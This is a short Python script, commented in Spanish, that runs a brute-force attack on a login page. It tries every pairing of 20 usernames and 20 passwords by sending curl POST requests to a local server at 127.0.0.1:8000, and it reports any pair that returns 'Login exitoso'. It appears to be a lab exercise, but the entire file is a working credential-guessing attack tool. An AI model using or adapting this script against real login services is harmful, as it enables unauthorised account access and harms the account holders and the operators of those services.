import subprocess
import json

# Usuarios y contraseñas a probar
usuarios = ["admin","maria", "juan", "carlos", "ana", "pedro", "lucia", "diego", "sofia", "miguel", "laura", "roberto", "carmen", "javier", "elena","fernando","patricia","ricardo","monica","alberto"]
contraseñas = ["admin123", "maria2024", "password123", "carlos456", "ana789", "pedro2024", "lucia123", "diego456", "sofia789", "miguel2024", "laura123", "roberto456", "carmen789", "javier2024", "elena123", "fernando456", "patricia789","ricardo2024","monica123","alberto456"]

url = "http://127.0.0.1:8000/login"

print("Iniciando ataque de fuerza bruta...")
print()

# Probar cada combinación
for usuario in usuarios:
    for contraseña in contraseñas:
        print(f"Probando credenciales conocidas: {usuario}:{contraseña}")
        
    
        # Hacer petición con curl
        data = json.dumps({"username": usuario, "password": contraseña})
        resultado = subprocess.run(
            ["curl", "-s", "-X", "POST", url, "-H", "Content-Type: application/json", "-d", data],
            capture_output=True,
            text=True
        )
        
        respuesta = resultado.stdout
        print(f"Respuesta: {respuesta}")
        
        # Si encuentra credenciales válidas
        if "Login exitoso" in respuesta:
            print(f"Credenciales válidas encontradas: {usuario}:{contraseña}")
        
        print()
        

        